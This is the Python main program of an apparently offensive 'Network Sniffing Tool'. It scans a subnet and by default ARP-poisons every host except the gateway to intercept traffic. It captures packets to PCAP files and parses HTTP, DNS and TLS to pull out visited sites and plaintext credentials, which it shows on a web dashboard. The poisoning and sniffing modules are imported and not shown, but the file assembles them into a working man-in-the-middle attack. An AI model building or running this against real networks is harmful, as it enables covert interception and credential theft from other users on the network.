#!/usr/bin/env python3
"""
Network Sniffing Tool - Main Application

A modular network sniffing tool for network discovery, ARP poisoning,
packet capture, and traffic analysis with a web dashboard.
"""
import os
import sys
import time
import signal
import logging
import threading
import argparse
from typing import Dict, List, Optional, Set, Tuple, Any

# Import modules
from utils.common import load_config, setup_logging, get_interface_info, get_default_gateway, get_subnet, ensure_directory
from discovery.arp_scan import ARPScanner
from discovery.network_map import NetworkMap
from mitm.poison import ARPPoisoner
from mitm.restore import ARPRestorer
from capture.sniffer import PacketSniffer
from capture.writer import PCAPWriter
from parser.http_parser import HTTPParser
from parser.dns_parser import DNSParser
from parser.tls_parser import TLSParser
from dashboard.app import Dashboard

# Global variables
running = True
dashboard_thread = None

def signal_handler(sig, frame):
    """
    Handle signals (e.g., Ctrl+C).
    """
    global running
    print("\nShutting down...")
    running = False

def parse_packet(packet, parsers, pcap_writer, dashboard):
    """
    Parse packet and update dashboard.
    
    Args:
        packet: Packet to parse
        parsers: List of parsers
        pcap_writer: PCAP writer
        dashboard: Dashboard
    """
    # Write packet to PCAP file
    if pcap_writer:
        pcap_writer.write_packet(packet)
    
    # Parse packet with each parser
    for parser in parsers:
        result = parser.parse_packet(packet)
        if result:
            # Add timestamp
            result['timestamp'] = time.time()
            
            # Update dashboard
            if dashboard:
                dashboard.add_traffic(result)
                
                # Handle specific result types
                if result['type'] == 'http_request' and result.get('host') and result.get('url'):
                    dashboard.add_visited_site({
                        'host': result['host'],
                        'url': result['url'],
                        'method': result['method'],
                        'timestamp': result['timestamp']
                    })
                
                elif result['type'] == 'tls_handshake' and result.get('sni'):
                    dashboard.add_visited_site({
                        'host': result['sni'],
                        'url': '/',
                        'method': 'TLS',
                        'timestamp': result['timestamp']
                    })
                
                # Handle credentials
                if result.get('credentials'):
                    cred = result['credentials']
                    cred['host'] = result.get('host', '')
                    cred['timestamp'] = result['timestamp']
                    dashboard.add_credential(cred)

def run_dashboard(dashboard):
    """
    Run dashboard in a separate thread.
    
    Args:
        dashboard: Dashboard instance
    """
    dashboard.start()

def main():
    """
    Main function.
    """
    global running, dashboard_thread
    
    # Parse command line arguments
    parser = argparse.ArgumentParser(description='Network Sniffing Tool')
    parser.add_argument('-c', '--config', default='config.yaml', help='Path to configuration file')
    parser.add_argument('-i', '--interface', help='Network interface to use')
    parser.add_argument('-t', '--target', help='Target subnet (e.g., 192.168.1.0/24)')
    parser.add_argument('-g', '--gateway', help='Gateway IP address')
    parser.add_argument('--no-mitm', action='store_true', help='Disable ARP poisoning')
    parser.add_argument('--no-capture', action='store_true', help='Disable packet capture')
    parser.add_argument('--no-dashboard', action='store_true', help='Disable web dashboard')
    args = parser.parse_args()
    
    # Load configuration
    config = load_config(args.config)
    
    # Override configuration with command line arguments
    if args.interface:
        config['network']['interface'] = args.interface
    if args.target:
        config['network']['target_subnet'] = args.target
    if args.gateway:
        config['network']['gateway_ip'] = args.gateway
    if args.no_mitm:
        config['mitm']['enabled'] = False
    if args.no_capture:
        config['capture']['enabled'] = False
    if args.no_dashboard:
        config['dashboard']['enabled'] = False
    
    # Set up logging
    logger = setup_logging(config)
    logger.info("Starting Network Sniffing Tool")
    
    # Set up signal handler
    signal.signal(signal.SIGINT, signal_handler)
    
    # Auto-detect network settings if not specified
    network_config = config.get('network', {})
    interface = network_config.get('interface')
    
    if not interface:
        # Get default gateway
        gateway_info = get_default_gateway()
        if gateway_info:
            interface = gateway_info.get('interface')
            if not network_config.get('gateway_ip'):
                config['network']['gateway_ip'] = gateway_info.get('ip')
    
    if not interface:
        logger.error("Could not auto-detect network interface")
        return 1
    
    # Get interface information
    interface_info = get_interface_info(interface)
    if not interface_info:
        logger.error(f"Could not get information for interface {interface}")
        return 1
    
    # Set interface in config
    config['network']['interface'] = interface
    
    # Auto-detect subnet if not specified
    if not network_config.get('target_subnet'):
        if 'ip' in interface_info and 'netmask' in interface_info:
            subnet = get_subnet(interface_info['ip'], interface_info['netmask'])
            config['network']['target_subnet'] = subnet
    
    # Auto-detect gateway IP if not specified
    if not network_config.get('gateway_ip'):
        gateway_info = get_default_gateway()
        if gateway_info:
            config['network']['gateway_ip'] = gateway_info.get('ip')
    
    # Log network settings
    logger.info(f"Using interface: {interface} ({interface_info.get('mac')})")
    logger.info(f"IP address: {interface_info.get('ip')}")
    logger.info(f"Target subnet: {config['network'].get('target_subnet')}")
    logger.info(f"Gateway IP: {config['network'].get('gateway_ip')}")
    
    # Create directories
    if config.get('capture', {}).get('save_pcap', True):
        ensure_directory(config.get('capture', {}).get('pcap_dir', './pcaps'))
    if config.get('parser', {}).get('save_extracted', True):
        ensure_directory(config.get('parser', {}).get('extract_dir', './extracted'))
    
    # Initialize components
    components = {}
    
    # Initialize ARP scanner
    scanner = ARPScanner(
        interface=interface,
        timeout=network_config.get('scan_timeout', 2.0)
    )
    components['scanner'] = scanner
    
    # Initialize network map
    network_map = NetworkMap(config, scanner)
    components['network_map'] = network_map
    
    # Initialize ARP poisoner if enabled
    if config.get('mitm', {}).get('enabled', True):
        poisoner = ARPPoisoner(
            interface=interface,
            attacker_mac=interface_info.get('mac')
        )
        components['poisoner'] = poisoner
        
        # Set gateway
        gateway_ip = config['network'].get('gateway_ip')
        if gateway_ip:
            # Get gateway MAC address
            gateway_hosts = scanner.scan(gateway_ip + '/32')
            gateway_mac = gateway_hosts.get(gateway_ip)
            
            if gateway_mac:
                poisoner.set_gateway(gateway_ip, gateway_mac)
                logger.info(f"Set gateway: {gateway_ip} ({gateway_mac})")
            else:
                logger.error(f"Could not get MAC address for gateway {gateway_ip}")
    
    # Initialize packet sniffer if enabled
    if config.get('capture', {}).get('enabled', True):
        sniffer = PacketSniffer(interface=interface)
        components['sniffer'] = sniffer
        
        # Set BPF filter
        bpf_filter = config.get('capture', {}).get('bpf_filter', '')
        if bpf_filter:
            sniffer.set_bpf_filter(bpf_filter)
        
        # Initialize PCAP writer if enabled
        if config.get('capture', {}).get('save_pcap', True):
            pcap_writer = PCAPWriter(
                output_dir=config.get('capture', {}).get('pcap_dir', './pcaps'),
                rotate_interval=config.get('capture', {}).get('rotate_interval', 3600),
                max_files=config.get('capture', {}).get('max_pcap_files', 24)
            )
            components['pcap_writer'] = pcap_writer
        else:
            pcap_writer = None
        
        # Initialize parsers
        parsers = []
        
        if config.get('parser', {}).get('http', True):
            http_parser = HTTPParser(
                extract_credentials=config.get('parser', {}).get('credentials', True)
            )
            parsers.append(http_parser)
            components['http_parser'] = http_parser
        
        if config.get('parser', {}).get('dns', True):
            dns_parser = DNSParser()
            parsers.append(dns_parser)
            components['dns_parser'] = dns_parser
        
        if config.get('parser', {}).get('tls', True):
            tls_parser = TLSParser()
            parsers.append(tls_parser)
            components['tls_parser'] = tls_parser
    
    # Initialize dashboard if enabled
    if config.get('dashboard', {}).get('enabled', True):
        dashboard = Dashboard(config)
        components['dashboard'] = dashboard
        
        # Start dashboard in a separate thread
        dashboard_thread = threading.Thread(
            target=run_dashboard,
            args=(dashboard,),
            daemon=True
        )
        dashboard_thread.start()
        logger.info(f"Started dashboard on http://{dashboard.host}:{dashboard.port}")
    else:
        dashboard = None
    
    try:
        # Start network scanning
        network_map.start_scanning(interval=30)
        logger.info("Started network scanning")
        
        # Start ARP poisoning if enabled
        if 'poisoner' in components:
            # Scan network to find hosts
            subnet = config['network'].get('target_subnet')
            if subnet:
                hosts = scanner.scan(subnet)
                logger.info(f"Found {len(hosts)} hosts on subnet {subnet}")
                
                # Add targets
                mitm_config = config.get('mitm', {})
                targets = mitm_config.get('targets', [])
                exclude = mitm_config.get('exclude', [])
                
                if targets:
                    # Add specific targets
                    for target_ip in targets:
                        if target_ip in hosts:
                            poisoner.add_target(target_ip, hosts[target_ip])
                else:
                    # Add all hosts except excluded ones
                    for ip, mac in hosts.items():
                        if ip not in exclude and ip != config['network'].get('gateway_ip'):
                            poisoner.add_target(ip, mac)
                
                # Start poisoning
                poisoner.start(interval=mitm_config.get('interval', 2.0))
                logger.info("Started ARP poisoning")
        
        # Start packet capture if enabled
        if 'sniffer' in components:
            # Set packet callback
            sniffer.set_packet_callback(
                lambda packet: parse_packet(packet, parsers, pcap_writer, dashboard)
            )
            
            # Start PCAP writer if enabled
            if pcap_writer:
                pcap_writer.start()
                logger.info("Started PCAP writer")
            
            # Start sniffer
            sniffer.start()
            logger.info("Started packet sniffing")
        
        # Main loop
        while running:
            time.sleep(1)
            
            # Update dashboard with network map
            if dashboard and network_map:
                dashboard.update_hosts(network_map.get_hosts())
                
                # Update DNS records
                if 'dns_parser' in components:
                    dashboard.update_dns_records(components['dns_parser'].get_domain_ips())
    
    except KeyboardInterrupt:
        pass
    
    finally:
        # Stop components
        logger.info("Stopping components...")
        
        # Stop network scanning
        if 'network_map' in components:
            components['network_map'].stop_scanning()
        
        # Stop packet sniffing
        if 'sniffer' in components:
            components['sniffer'].stop()
        
        # Stop PCAP writer
        if 'pcap_writer' in components:
            components['pcap_writer'].stop()
        
        # Stop ARP poisoning and restore ARP tables
        if 'poisoner' in components:
            poisoner = components['poisoner']
            poisoner.stop()
            
            # Restore ARP tables
            if 'gateway_ip' in config.get('network', {}) and poisoner.gateway_mac:
                restorer = ARPRestorer(interface)
                with poisoner.lock:
                    targets = poisoner.targets.copy()
                
                restorer.restore_multiple(
                    targets,
                    config['network']['gateway_ip'],
                    poisoner.gateway_mac
                )
                logger.info("Restored ARP tables")
        
        logger.info("Shutdown complete")
    
    return 0

if __name__ == "__main__":
    sys.exit(main())
